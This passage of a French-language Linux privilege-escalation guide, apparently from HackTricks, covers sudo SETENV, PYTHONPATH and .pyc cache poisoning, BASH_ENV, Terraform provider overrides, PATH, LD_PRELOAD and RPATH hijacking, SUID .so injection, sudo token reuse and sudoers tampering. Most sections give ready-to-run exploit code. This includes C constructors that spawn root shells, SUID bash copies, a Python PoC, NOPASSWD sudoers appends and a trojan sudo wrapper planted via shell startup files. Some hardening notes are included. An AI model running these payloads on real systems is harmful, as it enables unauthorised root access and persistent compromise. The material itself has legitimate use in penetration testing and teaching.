Une autorisation sudo sans restriction et avec accès root pour `prusaslicer` ou `prusa-slicer` mérite un examen si l’appelant peut choisir le projet `.3mf` à découper. Un projet peut contenir un script de post-traitement qui s’exécute lors de l’export du G-code ; des projets conçus à cet effet peuvent exécuter des commandes dans PrusaSlicer jusqu’à la version 2.6.1 ([CVE-2023-47268](https://security-tracker.debian.org/tracker/CVE-2023-47268)). Vérifiez la règle sudo effective, la version du binaire et les correctifs du fournisseur, la provenance du projet et si le chemin d’export concerné est exécuté avant de conclure que la frontière de privilèges peut être franchie. Un argument de projet fixe ou une politique `NOEXEC` effective peut changer le résultat. Le simple fait de trouver le logiciel de découpe installé ne suffit pas à établir une voie d’escalade de privilèges.

### SETENV

Cette directive permet à l’utilisateur de **définir une variable d’environnement** lors de l’exécution d’une commande :

```bash
$ sudo -l
User waldo may run the following commands on admirer:
    (ALL) SETENV: /opt/scripts/admin_tasks.sh
```

Cet exemple, **inspiré de la machine Admirer de HTB**, était **vulnérable** au **détournement de PYTHONPATH** , qui permettait de charger une bibliothèque Python arbitraire lors de l’exécution du script en tant que root :

```bash
sudo PYTHONPATH=/dev/shm/ /opt/scripts/admin_tasks.sh
```

### <span class="translation-source-anchor" id="writable-__pycache__--pyc-poisoning-in-sudo-allowed-python-imports"></span>Empoisonnement de `__pycache__` / `.pyc` accessibles en écriture dans des imports Python autorisés par sudo

Si un **script Python autorisé par sudo** importe un module dont le répertoire de paquet contient un **`__pycache__` accessible en écriture**, vous pourrez peut-être remplacer le fichier `.pyc` en cache et exécuter du code en tant qu’utilisateur privilégié lors du prochain import.<sup>[[30]](#references)</sup>

- Pourquoi cela fonctionne :
  - CPython stocke les caches de bytecode dans `__pycache__/module.cpython-<ver>.pyc`.<sup>[[31]](#references)</sup>
  - L’interpréteur valide l’**en-tête** (métadonnées de nombre magique et d’horodatage/de hachage liées au code source), puis exécute l’objet code sérialisé stocké après cet en-tête.
  - Si vous pouvez **supprimer puis recréer** le fichier en cache parce que le répertoire est accessible en écriture, un fichier `.pyc` appartenant à root mais non modifiable peut tout de même être remplacé.
- Chemin typique :
  - `sudo -l` affiche un script ou un wrapper Python que vous pouvez exécuter en tant que root.
  - Ce script importe un module local depuis `/opt/app/`, `/usr/local/lib/...`, etc.
  - Le répertoire `__pycache__` du module importé est accessible en écriture par votre utilisateur ou par tous.

Énumération rapide :

```bash
sudo -l
find / -type d -name __pycache__ -writable 2>/dev/null
find / -type f -path '*/__pycache__/*.pyc' -ls 2>/dev/null
```

Si vous pouvez examiner le script privilégié, identifiez les modules importés et leur chemin de cache :<sup>[[32]](#references)</sup>

```bash
grep -R "^import \\|^from " /opt/target/ 2>/dev/null
python3 - <<'PY'
import importlib.util
spec = importlib.util.find_spec("target_module")
print(spec.origin)
print(spec.cached)
PY
```

Déroulement de l’exploitation :

1. Exécutez une fois le script autorisé par sudo afin que Python crée le fichier de cache légitime s’il n’existe pas déjà.
2. Lisez les 16 premiers octets du fichier `.pyc` légitime et réutilisez-les dans le fichier empoisonné.
3. Compilez un objet code contenant une charge utile, sérialisez-le avec `marshal.dumps(...)`, supprimez le fichier de cache d’origine et recréez-le avec l’en-tête d’origine suivi de votre bytecode malveillant.
4. Relancez le script autorisé par sudo afin que l’import exécute votre charge utile en tant que root.

Remarques importantes :

- Réutiliser l’en-tête d’origine est essentiel, car Python compare les métadonnées du cache au fichier source, et non le contenu du bytecode à celui du source.
- C’est particulièrement utile lorsque le fichier source appartient à root et n’est pas accessible en écriture, mais que le répertoire `__pycache__` qui le contient l’est.
- `PYTHONDONTWRITEBYTECODE=1` et `python -B` empêchent Python d’écrire de nouveaux fichiers `.pyc` ; ils **n’empêchent pas** le chargement d’un cache déjà valide et remplacé par un attaquant. La question déterminante est de savoir si un utilisateur moins privilégié peut remplacer un cache que l’import privilégié acceptera. Avant de charger le bytecode mis en cache, Python vérifie les métadonnées d’horodatage et de taille ou de hachage. Consultez la [référence sur les imports Python](https://docs.python.org/3.12/reference/import.html#cached-bytecode-invalidation) et la [documentation de la ligne de commande](https://docs.python.org/3.12/using/cmdline.html#envvar-PYTHONDONTWRITEBYTECODE).

Structure minimale d’une preuve de concept :

```python
import marshal, pathlib, subprocess, tempfile

pyc = pathlib.Path("/opt/app/__pycache__/target.cpython-312.pyc")
header = pyc.read_bytes()[:16]
payload = "import os; os.system('cp /bin/bash /tmp/rbash && chmod 4755 /tmp/rbash')"

with tempfile.TemporaryDirectory() as d:
    src = pathlib.Path(d) / "x.py"
    src.write_text(payload)
    code = compile(src.read_text(), str(src), "exec")
    pyc.unlink()
    pyc.write_bytes(header + marshal.dumps(code))

subprocess.run(["sudo", "/opt/app/runner.py"])
```

Hardening:

- Assurez-vous qu’aucun répertoire du chemin d’importation Python privilégié, y compris `__pycache__`, n’est accessible en écriture aux utilisateurs peu privilégiés.
- Vérifiez la propriété et les permissions des répertoires de cache, y compris celles des fichiers `.pyc` existants. Désactiver l’écriture du bytecode peut réduire la création de nouveaux caches, mais ne neutralise pas un cache existant qui peut être remplacé.
- Traitez les modules Python locaux accessibles en écriture et les répertoires de cache accessibles en écriture comme vous traiteriez des scripts shell ou des bibliothèques partagées accessibles en écriture et exécutés par root.

### <span class="translation-source-anchor" id="bash_env-preserved-via-sudo-env_keep--root-shell"></span>BASH_ENV conservé via sudo env_keep → shell root

Si sudoers conserve `BASH_ENV` (par ex. `Defaults env_keep+="ENV BASH_ENV"`), vous pouvez exploiter le comportement de démarrage non interactif de Bash pour exécuter du code arbitraire en tant que root lors de l’appel d’une commande autorisée.<sup>[[24]](#references)</sup>

- Pourquoi cela fonctionne : dans le cas des shells non interactifs, Bash évalue `$BASH_ENV` et source ce fichier avant d’exécuter le script cible. De nombreuses règles sudo autorisent l’exécution d’un script ou d’un wrapper shell. Si sudo conserve `BASH_ENV`, votre fichier est sourcé avec les privilèges de root.<sup>[[23]](#references)</sup>

- Requirements:
  - Une règle sudo que vous pouvez exécuter (toute cible qui appelle `/bin/bash` en mode non interactif, ou tout script Bash).
  - `BASH_ENV` figure dans `env_keep` (vérifiez avec `sudo -l`).

- PoC:

```bash
cat > /dev/shm/shell.sh <<'EOF'
#!/bin/bash
/bin/bash
EOF
chmod +x /dev/shm/shell.sh
BASH_ENV=/dev/shm/shell.sh sudo /usr/bin/systeminfo   # or any permitted script/binary that triggers bash
# You should now have a root shell
```

- Hardening:
  - Retirez `BASH_ENV` (et `ENV`) de `env_keep` ; privilégiez `env_reset`.
  - Évitez les wrappers shell pour les commandes autorisées par sudo ; utilisez des binaires minimaux.
  - Envisagez la journalisation des entrées/sorties de sudo et la mise en place d’alertes en cas d’utilisation de variables d’environnement conservées.

### <span class="translation-source-anchor" id="terraform-via-sudo-with-preserved-home-env_reset"></span>Terraform via sudo avec HOME conservé (!env_reset)

Lorsque sudo autorise l’exécution de Terraform avec un utilisateur plus privilégié, `!env_reset` est un indice qui doit vous inciter à vérifier quelles variables d’environnement sont effectivement conservées par cette règle précise. Vérifiez la valeur effective de `HOME` ou de `TF_CLI_CONFIG_FILE` avant de considérer un fichier `.terraformrc` ou `terraform.rc` accessible en écriture à l’appelant comme la configuration CLI active. Une entrée `provider_installation.dev_overrides` n’a d’importance que si la commande Terraform définie charge ce fournisseur et que l’appelant peut placer son exécutable dans le répertoire sélectionné.<sup>[[25]](#references)</sup>

- Indiquez le fournisseur requis dans un répertoire accessible en écriture et déposez-y un plug-in malveillant portant le nom du fournisseur (p. ex. `terraform-provider-examples`) :

```hcl
# ~/.terraformrc
provider_installation {
  dev_overrides {
    "previous.htb/terraform/examples" = "/dev/shm"
  }
  direct {}
}
```

```bash
cat >/dev/shm/terraform-provider-examples <<'EOF'
#!/bin/bash
cp /bin/bash /var/tmp/rootsh
chown root:root /var/tmp/rootsh
chmod 6777 /var/tmp/rootsh
EOF
chmod +x /dev/shm/terraform-provider-examples
sudo /usr/bin/terraform -chdir=/opt/examples apply
```

Terraform échouera à la négociation du plug-in Go, mais exécutera la charge utile en tant que root avant de s'arrêter, laissant derrière lui un shell SUID.

### <span class="translation-source-anchor" id="tf_var-overrides--symlink-validation-bypass"></span>Remplacements TF_VAR + contournement de la validation des liens symboliques

Les variables Terraform peuvent être fournies via des variables d'environnement `TF_VAR_<name>` si la règle sudo concernée les conserve. Une **lecture** via un lien symbolique source nécessite également un fournisseur qui suit le lien et copie le résultat protégé vers une destination lisible par l'appelant. Une **écriture** via un lien symbolique de destination nécessite séparément une entrée de destination contrôlée par l'appelant et un fournisseur privilégié qui la suit lors de l'écriture ; une tâche planifiée ultérieure n'est qu'une conséquence possible. Avant de tester l'une ou l'autre méthode, examinez l'autorisation sudo exacte, les fichiers `.tf` concernés, la configuration CLI sélectionnée et les propriétaires des chemins à l'aide de commandes en lecture seule telles que `sudo -l`, `stat` et `readlink`. Les validations lexicales faibles telles que `strcontains(var.source_path, "/root/examples/") && !strcontains(var.source_path, "..")` ne résolvent pas les liens symboliques :<sup>[[25]](#references)</sup>

```bash
mkdir -p /dev/shm/root/examples
ln -s /root/root.txt /dev/shm/root/examples/flag
TF_VAR_source_path=/dev/shm/root/examples/flag sudo /usr/bin/terraform -chdir=/opt/examples apply
cat /home/$USER/docker/previous/public/examples/flag
```

Terraform suit le lien symbolique et copie le véritable `/root/root.txt` vers une destination lisible par l'attaquant. La même méthode peut servir à **écrire** dans des chemins privilégiés en créant à l'avance des liens symboliques de destination (p. ex. en faisant pointer le chemin de destination du fournisseur vers un emplacement dans `/etc/cron.d/`).

### requiretty / !requiretty

Sur certaines anciennes distributions, sudo peut être configuré avec `requiretty`, ce qui oblige sudo à s'exécuter uniquement depuis un TTY interactif. Si `!requiretty` est défini (ou si l'option est absente), sudo peut être exécuté depuis des contextes non interactifs tels que des shells inversés, des tâches cron ou des scripts.

```bash
Defaults !requiretty
```

Il ne s'agit pas en soi d'une vulnérabilité directe, mais cela élargit les situations dans lesquelles les règles sudo peuvent être exploitées sans avoir besoin d'un PTY complet.

### <span class="translation-source-anchor" id="sudo-env_keeppath--insecure-secure_path--path-hijack"></span>Sudo env_keep+=PATH / secure_path non sécurisé → détournement de PATH

Si `sudo -l` indique `env_keep+=PATH` ou un `secure_path` contenant des entrées accessibles en écriture par un attaquant (p. ex. `/home/<user>/bin`), une commande externe sans chemin explicite dans la cible autorisée par sudo peut être supplantée.<sup>[[3]](#references)</sup> L'absence d'un `secure_path` effectif mérite également d'être examinée **si** l'environnement sudo de la commande conserve un `PATH` contrôlé par l'appelant ; son absence ne prouve pas à elle seule que c'est le cas. Lisez le script autorisé sans l'exécuter, puis vérifiez la règle RunAs et les arguments exacts, le chemin de recherche de commandes effectif et la présence, dans un répertoire antérieur accessible en écriture et traversable, d'un fichier portant le nom de la commande. L'authentification, `NOEXEC`, les commandes internes du shell et les chemins de commande absolus peuvent modifier le résultat.

- Conditions requises : une règle sudo (souvent `NOPASSWD`) exécutant un script ou un binaire qui appelle des commandes sans chemin absolu (`free`, `df`, `ps`, etc.) et une entrée de PATH accessible en écriture, consultée en premier.

```bash
cat > ~/bin/free <<'EOF'
#!/bin/bash
chmod +s /bin/bash
EOF
chmod +x ~/bin/free
sudo /usr/local/bin/system_status.sh   # calls free → runs our trojan
bash -p                                # root shell via SUID bit
```

### <span class="translation-source-anchor" id="sudo-execution-bypassing-paths"></span>Contourner les chemins lors de l'exécution avec sudo
**Parcourez** d'autres fichiers ou utilisez des **liens symboliques**. Par exemple, dans le fichier sudoers : _hacker10 ALL= (root) /bin/less /var/log/\*_

```bash
sudo less /var/logs/anything
less>:e /etc/shadow #Jump to read other files using privileged less
```

```bash
ln /etc/shadow /var/log/new
sudo less /var/log/new #Use symlinks to read any file
```

Si un **caractère générique** est utilisé (\*), c'est encore plus facile :

```bash
sudo less /var/log/../../etc/shadow #Read shadow
sudo less /var/log/something /etc/shadow #Red 2 files
```

**Contre-mesures** : [https://blog.compass-security.com/2012/10/dangerous-sudoers-entries-part-5-recapitulation/](https://blog.compass-security.com/2012/10/dangerous-sudoers-entries-part-5-recapitulation/)

### <span class="translation-source-anchor" id="sudo-commandsuid-binary-without-command-path"></span>Commande sudo/binaire SUID sans chemin de commande

Si l’**autorisation sudo** est accordée pour une seule commande **sans préciser le chemin** : _hacker10 ALL= (root) less_ , vous pouvez l’exploiter en modifiant la variable PATH.

```bash
export PATH=/tmp:$PATH
#Put your backdoor in /tmp and name it "less"
sudo less
```

Cette technique peut également être utilisée si un binaire **suid** **exécute une autre commande sans en préciser le chemin (vérifiez toujours avec** _**strings**_ **le contenu d’un binaire SUID suspect)**.

[Exemples de charges utiles à exécuter.](../../processes-crontab-systemd-dbus/payloads-to-execute.md)

### <span class="translation-source-anchor" id="suid-binary-with-command-path"></span>Binaire SUID avec chemin de commande

Si le binaire **suid** **exécute une autre commande en précisant son chemin**, vous pouvez alors essayer d’**exporter une fonction** portant le nom de la commande appelée par le fichier suid.

Par exemple, si un binaire suid appelle _**/usr/sbin/service apache2 start**_ , vous devez essayer de créer la fonction et de l’exporter :

```bash
function /usr/sbin/service() { cp /bin/bash /tmp && chmod +s /tmp/bash && /tmp/bash -p; }
export -f /usr/sbin/service
```

Ensuite, lorsque vous appelez le binaire suid, cette fonction sera exécutée.

### <span class="translation-source-anchor" id="custom-suid-copy-wrappers"></span>Enveloppes personnalisées de copie SUID

Un utilitaire SUID appartenant à root qui accepte des chemins source et destination peut franchir deux frontières de confiance distinctes. S’il construit une commande shell à partir de l’un ou l’autre argument (par exemple, en transmettant une commande `cp` construite à `system()`), les métacaractères du shell peuvent exécuter une autre commande avec ses privilèges effectifs. Même s’il invoque `cp` de manière sûre, sans shell, une destination sans restriction peut permettre une écriture privilégiée arbitraire dans des fichiers tels que `/etc/passwd`. Examinez le traitement des arguments de l’enveloppe, le comportement de l’UID effectif, les restrictions de destination et vérifiez si le fichier copié conserve un contenu contrôlé par l’appelant ; une erreur générique de `cp` ou le seul bit SUID ne prouve pas la présence de l’un ou l’autre chemin d’attaque. Énumérez le binaire et ses permissions de manière passive avant tout test manuel.

### <span class="translation-source-anchor" id="writable-script-executed-by-a-suid-wrapper"></span>Script modifiable exécuté par une enveloppe SUID

Une erreur de configuration courante dans les applications personnalisées consiste à utiliser une enveloppe binaire SUID appartenant à root qui exécute un script lui-même modifiable par des utilisateurs peu privilégiés.

Schéma typique :

```c
int main(void) {
    system("/bin/bash /usr/local/bin/backup.sh");
}
```

Si `/usr/local/bin/backup.sh` est modifiable, vous pouvez y ajouter des commandes de charge utile, puis exécuter l’enveloppe SUID :

```bash
echo 'cp /bin/bash /var/tmp/rootbash; chmod 4755 /var/tmp/rootbash' >> /usr/local/bin/backup.sh
/usr/local/bin/backup_wrap
/var/tmp/rootbash -p
```

Vérifications rapides :

```bash
find / -perm -4000 -type f 2>/dev/null
strings /path/to/suid_wrapper | grep -E '/bin/bash|\\.sh'
ls -l /usr/local/bin/backup.sh
```

Ce vecteur d’attaque est particulièrement courant dans les enveloppes de « maintenance » ou de « sauvegarde » fournies dans `/usr/local/bin`.

### <span class="translation-source-anchor" id="ld_preload--ld_library_path"></span>LD_PRELOAD et **LD_LIBRARY_PATH**

La variable d’environnement **LD_PRELOAD** sert à spécifier une ou plusieurs bibliothèques partagées (fichiers .so) que le chargeur doit charger avant toutes les autres, y compris la bibliothèque C standard (`libc.so`). Ce processus est appelé préchargement d’une bibliothèque.

Toutefois, afin de préserver la sécurité du système et d’empêcher l’exploitation de cette fonctionnalité, en particulier avec les exécutables **suid/sgid** , le système impose certaines conditions :

- Le chargeur ignore **LD_PRELOAD** pour les exécutables dont l’identifiant utilisateur réel (_ruid_) ne correspond pas à l’identifiant utilisateur effectif (_euid_).
- Pour les exécutables suid/sgid, seules les bibliothèques situées dans les chemins standard et portant également le bit suid/sgid sont préchargées.

Une élévation de privilèges peut se produire si vous pouvez exécuter des commandes avec `sudo` et que la sortie de `sudo -l` contient l’instruction **env_keep+=LD_PRELOAD**. Cette configuration permet à la variable d’environnement **LD_PRELOAD** de persister et d’être prise en compte même lorsque des commandes sont exécutées avec `sudo`, ce qui peut entraîner l’exécution de code arbitraire avec des privilèges élevés.<sup>[[9]](#references)</sup>

```
Defaults        env_keep += LD_PRELOAD
```

Enregistrez sous **/tmp/pe.c**

```c
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>
#include <unistd.h>

void _init() {
    unsetenv("LD_PRELOAD");
    setgid(0);
    setuid(0);
    system("/bin/bash");
}
```

Ensuite, **compilez-le** avec :

```bash
cd /tmp
gcc -fPIC -shared -o pe.so pe.c -nostartfiles
```

Enfin, **élevez les privilèges** en exécutant

```bash
sudo LD_PRELOAD=./pe.so <COMMAND> #Use any command you can run with sudo
```

> [!CAUTION]
> Une élévation de privilèges similaire peut être exploitée si l’attaquant contrôle la variable d’environnement **LD_LIBRARY_PATH** , car il contrôle le chemin dans lequel les bibliothèques seront recherchées.

```c
#include <stdio.h>
#include <stdlib.h>

static void hijack() __attribute__((constructor));

void hijack() {
        unsetenv("LD_LIBRARY_PATH");
        setresuid(0,0,0);
        system("/bin/bash -p");
}
```

```bash
# Compile & execute
cd /tmp
gcc -o /tmp/libcrypt.so.1 -shared -fPIC /home/user/tools/sudo/library_path.c
sudo LD_LIBRARY_PATH=/tmp <COMMAND>
```

### <span class="translation-source-anchor" id="suid-binary--so-injection"></span>Binaire SUID – injection de .so

Lorsqu’on rencontre un binaire doté de permissions **SUID** qui semble inhabituel, il est conseillé de vérifier s’il charge correctement les fichiers **.so** . Pour cela, exécutez la commande suivante :<sup>[[17]](#references)</sup>

```bash
strace <SUID-BINARY> 2>&1 | grep -i -E "open|access|no such file"
```

Par exemple, une erreur telle que _"open(“/path/to/.config/libcalc.so”, O_RDONLY) = -1 ENOENT (No such file or directory)"_ indique une possibilité d’exploitation.

Pour l’exploiter, créez un fichier C, par exemple _"/path/to/.config/libcalc.c"_, contenant le code suivant :

```c
#include <stdio.h>
#include <stdlib.h>

static void inject() __attribute__((constructor));

void inject(){
    system("cp /bin/bash /tmp/bash && chmod +s /tmp/bash && /tmp/bash -p");
}
```

Une fois compilé et exécuté, ce code vise à élever les privilèges en modifiant les permissions de fichiers et en exécutant un shell avec des privilèges élevés.

Compilez le fichier C ci-dessus en un objet partagé (.so) avec :

```bash
gcc -shared -o /path/to/.config/libcalc.so -fPIC /path/to/.config/libcalc.c
```

Enfin, l’exécution du binaire SUID concerné devrait déclencher l’exploitation et permettre une éventuelle compromission du système.

## <span class="translation-source-anchor" id="shared-object-hijacking"></span>Détournement d’objet partagé

```bash
# Lets find a SUID using a non-standard library
ldd some_suid
something.so => /lib/x86_64-linux-gnu/something.so

# The SUID also loads libraries from a custom location where we can write
readelf -d payroll  | grep PATH
0x000000000000001d (RUNPATH)            Library runpath: [/development]
```

Maintenant que nous avons trouvé un binaire SUID qui charge une bibliothèque depuis un dossier dans lequel nous pouvons écrire, créons-y la bibliothèque sous le nom requis :

```c
//gcc src.c -fPIC -shared -o /development/libshared.so
#include <stdio.h>
#include <stdlib.h>

static void hijack() __attribute__((constructor));

void hijack() {
        setresuid(0,0,0);
        system("/bin/bash -p");
}
```

Si vous obtenez une erreur telle que

```shell-session
./suid_bin: symbol lookup error: ./suid_bin: undefined symbol: a_function_name
```

cela signifie que la bibliothèque générée doit contenir une fonction appelée `a_function_name`.

### GTFOBins

[**GTFOBins**](https://gtfobins.github.io) est une liste sélectionnée de binaires Unix qu’un attaquant peut exploiter pour contourner les restrictions de sécurité locales. [**GTFOArgs**](https://gtfoargs.github.io/) en est l’équivalent pour les cas où vous pouvez **uniquement injecter des arguments** dans une commande.

Le projet rassemble les fonctions légitimes des binaires Unix qui peuvent être détournées pour sortir de shells restreints, élever ou conserver des privilèges élevés, transférer des fichiers, ouvrir des shells liés ou inversés et faciliter d’autres tâches post-exploitation.

```bash
gdb -nx -ex '!sh' -ex quit
sudo mysql -e '! /bin/sh'
strace -o /dev/null /bin/sh
sudo awk 'BEGIN {system("/bin/sh")}'
```


{{#ref}}
https://gtfobins.github.io/
{{#endref}}


{{#ref}}
https://gtfoargs.github.io/
{{#endref}}

### FallOfSudo

Si vous pouvez accéder à `sudo -l`, vous pouvez utiliser l’outil [**FallOfSudo**](https://github.com/CyberOne-Security/FallofSudo) pour vérifier s’il trouve un moyen d’exploiter une règle sudo.

### <span class="translation-source-anchor" id="reusing-sudo-tokens"></span>Réutilisation des jetons sudo

Si vous avez un **accès sudo** mais pas le mot de passe, vous pouvez élever vos privilèges en **attendant l’exécution d’une commande sudo, puis en détournant le jeton de session**.<sup>[[18]](#references)</sup>

Conditions requises pour élever ses privilèges :

- Vous avez déjà un shell en tant qu’utilisateur « _sampleuser_ »
- « _sampleuser_ » a **utilisé `sudo`** pour exécuter une commande au cours des **15 dernières minutes** (par défaut, c’est la durée de validité du jeton sudo qui permet d’utiliser `sudo` sans saisir de mot de passe)
- `cat /proc/sys/kernel/yama/ptrace_scope` renvoie 0
- `gdb` est accessible (vous pouvez le téléverser)

(Vous pouvez activer temporairement `ptrace_scope` avec `echo 0 | sudo tee /proc/sys/kernel/yama/ptrace_scope`, ou le faire de manière permanente en modifiant `/etc/sysctl.d/10-ptrace.conf` et en définissant `kernel.yama.ptrace_scope = 0`)

Si toutes ces conditions sont réunies, **vous pouvez élever vos privilèges à l’aide de :** [**https://github.com/nongiach/sudo_inject**](https://github.com/nongiach/sudo_inject)

- Le **premier exploit** (`exploit.sh`) crée le binaire `activate_sudo_token` dans _/tmp_. Vous pouvez l’utiliser pour **activer le jeton sudo dans votre session** (vous n’obtiendrez pas automatiquement un shell root ; exécutez `sudo su`) :

```bash
bash exploit.sh
/tmp/activate_sudo_token
sudo su
```

- Le **deuxième exploit** (`exploit_v2.sh`) crée un shell sh dans _/tmp_ **appartenant à root et doté du bit setuid**

```bash
bash exploit_v2.sh
/tmp/sh -p
```

- Le **troisième exploit** (`exploit_v3.sh`) **crée un fichier sudoers** qui rend les **jetons sudo permanents et permet à tous les utilisateurs d’utiliser sudo**

```bash
bash exploit_v3.sh
sudo su
```

### <span class="translation-source-anchor" id="varrunsudotsusername"></span>/var/run/sudo/ts/\<Nom d’utilisateur>

Si vous disposez de **droits d’écriture** sur le dossier ou sur l’un des fichiers qu’il contient, vous pouvez utiliser le binaire [**write_sudo_token**](https://github.com/nongiach/sudo_inject/tree/master/extra_tools) pour **créer un jeton sudo pour un utilisateur et un PID**.\
Par exemple, si vous pouvez écraser le fichier _/var/run/sudo/ts/sampleuser_ et que vous avez un shell en tant que cet utilisateur avec le PID 1234, vous pouvez **obtenir des privilèges sudo** sans connaître le mot de passe, en procédant ainsi :

```bash
./write_sudo_token 1234 > /var/run/sudo/ts/sampleuser
```

### /etc/sudoers, /etc/sudoers.d

Le fichier `/etc/sudoers` et les fichiers du répertoire `/etc/sudoers.d` définissent qui peut utiliser `sudo` et de quelle manière. Par défaut, ces fichiers **ne peuvent être lus que par l’utilisateur root et le groupe root**.\
**Si** vous pouvez **lire** ce fichier, vous pourriez **obtenir des informations intéressantes** ; si vous pouvez **écrire** dans un fichier, vous pourrez **élever vos privilèges**.

```bash
ls -l /etc/sudoers /etc/sudoers.d/
ls -ld /etc/sudoers.d/
```

Si vous pouvez écrire, vous pouvez abuser de cette permission

```bash
echo "$(whoami) ALL=(ALL) NOPASSWD: ALL" >> /etc/sudoers
echo "$(whoami) ALL=(ALL) NOPASSWD: ALL" >> /etc/sudoers.d/README
```

Autre façon d’abuser de ces permissions :

```bash
# makes it so every terminal can sudo
echo "Defaults !tty_tickets" > /etc/sudoers.d/win
# makes it so sudo never times out
echo "Defaults timestamp_timeout=-1" >> /etc/sudoers.d/win
```

### DOAS

Il existe des alternatives au binaire `sudo`, comme `doas` sous OpenBSD. N’oubliez pas de vérifier sa configuration dans `/etc/doas.conf`

```bash
permit nopass demo as root cmd vim
permit nopass demo as root cmd python3
permit nopass keepenv demo as root cmd /opt/backup.sh
```

Si `doas` autorise l’utilisation d’un éditeur ou d’un interpréteur, vérifiez les échappées de type GTFOBins :

```bash
doas vim
:!/bin/sh
```

Une règle `doas` permettant l’exécution en tant que root de la version originale de `dstat`, basée sur Python, justifie également de vérifier le chemin des plugins. Son [manuel](https://github.com/dstat-real/dstat/blob/master/docs/dstat.1) et son [code source](https://github.com/dstat-real/dstat/blob/master/dstat) indiquent `/usr/share/dstat/` et `/usr/local/share/dstat/` parmi les emplacements des greffons `dstat_*.py`. Si l’utilisateur actuel peut écrire dans un emplacement réellement utilisé par la version installée et y effectuer des recherches, un greffon sélectionné peut s’exécuter avec l’identité RunAs de `doas`. Vérifiez la règle effective, la recherche des greffons dans cette version, les permissions ou ACL du répertoire et de ses parents, ainsi que la capacité de l’appelant à sélectionner un greffon ; une règle `dstat` ou un répertoire accessible en écriture ne constitue qu’un indice. D’autres implémentations de `dstat` peuvent utiliser des systèmes de greffons différents. Inspectez les métadonnées sans charger de greffon.

### <span class="translation-source-anchor" id="sudo-hijacking"></span>Détournement de sudo

Si vous savez qu’un **utilisateur se connecte habituellement à une machine et utilise `sudo`** pour élever ses privilèges, et que vous avez obtenu un shell dans le contexte de cet utilisateur, vous pouvez **créer un nouvel exécutable sudo** qui exécutera votre code en tant que root, puis la commande de l’utilisateur. Ensuite, **modifiez le $PATH** du contexte utilisateur (par exemple en ajoutant le nouveau chemin dans .bash_profile) afin que votre exécutable sudo soit lancé lorsque l’utilisateur exécute sudo.

Notez que si l’utilisateur utilise un autre shell (et non bash), vous devrez modifier d’autres fichiers pour ajouter le nouveau chemin. Par exemple, [sudo-piggyback](https://github.com/APTy/sudo-piggyback) modifie `~/.bashrc`, `~/.zshrc`, `~/.bash_profile`. Vous trouverez un autre exemple dans [bashdoor.py](https://github.com/n00py/pOSt-eX/blob/master/empire_modules/bashdoor.py)

Ou en exécutant quelque chose comme :

```bash
cat >/tmp/sudo <<EOF
#!/bin/bash
/usr/bin/sudo whoami > /tmp/privesc
/usr/bin/sudo "\$@"
EOF
chmod +x /tmp/sudo
echo ‘export PATH=/tmp:$PATH’ >> $HOME/.zshenv # or ".bashrc" or any other

# From the victim
zsh
echo $PATH
sudo ls
```

## <span class="translation-source-anchor" id="shared-library"></span>Bibliothèque partagée

### ld.so

Le fichier `/etc/ld.so.conf` indique **d’où proviennent les fichiers de configuration chargés**. En général, ce fichier contient le chemin suivant : `include /etc/ld.so.conf.d/*.conf`

Cela signifie que les fichiers de configuration de `/etc/ld.so.conf.d/*.conf` seront lus. Ces fichiers de configuration **pointent vers d’autres dossiers** dans lesquels des **bibliothèques** seront **recherchées** . Par exemple, le contenu de `/etc/ld.so.conf.d/libc.conf` est `/usr/local/lib`. **Cela signifie que le système recherchera des bibliothèques dans `/usr/local/lib`**.

Si, pour une raison quelconque, **un utilisateur dispose de permissions d’écriture** sur l’un des chemins indiqués : `/etc/ld.so.conf`, `/etc/ld.so.conf.d/`, n’importe quel fichier de `/etc/ld.so.conf.d/` ou n’importe quel dossier indiqué dans le fichier de configuration `/etc/ld.so.conf.d/*.conf`, il pourrait être en mesure d’élever ses privilèges.\
Consultez la page suivante pour découvrir **comment exploiter cette mauvaise configuration** :


{{#ref}}
../../interesting-files-permissions/ld.so.conf-example.md
{{#endref}}

### RPATH

```
level15@nebula:/home/flag15$ readelf -d flag15 | egrep "NEEDED|RPATH"
 0x00000001 (NEEDED)                     Shared library: [libc.so.6]
 0x0000000f (RPATH)                      Library rpath: [/var/tmp/flag15]

level15@nebula:/home/flag15$ ldd ./flag15
 linux-gate.so.1 =>  (0x0068c000)
 libc.so.6 => /lib/i386-linux-gnu/libc.so.6 (0x00110000)
 /lib/ld-linux.so.2 (0x005bb000)
```

En copiant la bibliothèque dans `/var/tmp/flag15/`, le programme l’utilisera à cet emplacement, comme spécifié dans la variable `RPATH`.

```
level15@nebula:/home/flag15$ cp /lib/i386-linux-gnu/libc.so.6 /var/tmp/flag15/

level15@nebula:/home/flag15$ ldd ./flag15
 linux-gate.so.1 =>  (0x005b0000)
 libc.so.6 => /var/tmp/flag15/libc.so.6 (0x00110000)
 /lib/ld-linux.so.2 (0x00737000)
```

Créez ensuite une bibliothèque malveillante dans `/var/tmp` avec `gcc -fPIC -shared -static-libgcc -Wl,--version-script=version,-Bstatic exploit.c -o libc.so.6`

```c
#include<stdlib.h>
#define SHELL "/bin/sh"

int __libc_start_main(int (*main) (int, char **, char **), int argc, char ** ubp_av, void (*init) (void), void (*fini) (void), void (*rtld_fini) (void), void (* stack_end))
{
 char *file = SHELL;
 char *argv[] = {SHELL,0};
 setresuid(geteuid(),geteuid(), geteuid());
 execve(file,argv,0);
}
```

## <span class="translation-source-anchor" id="capabilities"></span>Capacités

Les capacités Linux fournissent à un processus un **sous-ensemble des privilèges root disponibles**. Cela divise efficacement les **privilèges root en unités plus petites et distinctes**. Chacune de ces unités peut ensuite être accordée indépendamment aux processus. Ainsi, l’ensemble des privilèges est réduit, ce qui diminue les risques d’exploitation.\
Consultez la page suivante pour **en savoir plus sur les capacités et la manière d’en abuser** :


{{#ref}}
../../interesting-files-permissions/linux-capabilities.md
{{#endref}}

## <span class="translation-source-anchor" id="directory-permissions"></span>Permissions de répertoire

Dans un répertoire, le **bit « exécution »** signifie que l’utilisateur concerné peut faire « **cd** » dans le dossier.\
Le bit **« lecture »** signifie que l’utilisateur peut **lister** les **fichiers**, tandis que le bit **« écriture »** signifie que l’utilisateur peut **supprimer** et **créer** de nouveaux **fichiers**.

## <span class="translation-source-anchor" id="acls"></span>ACL

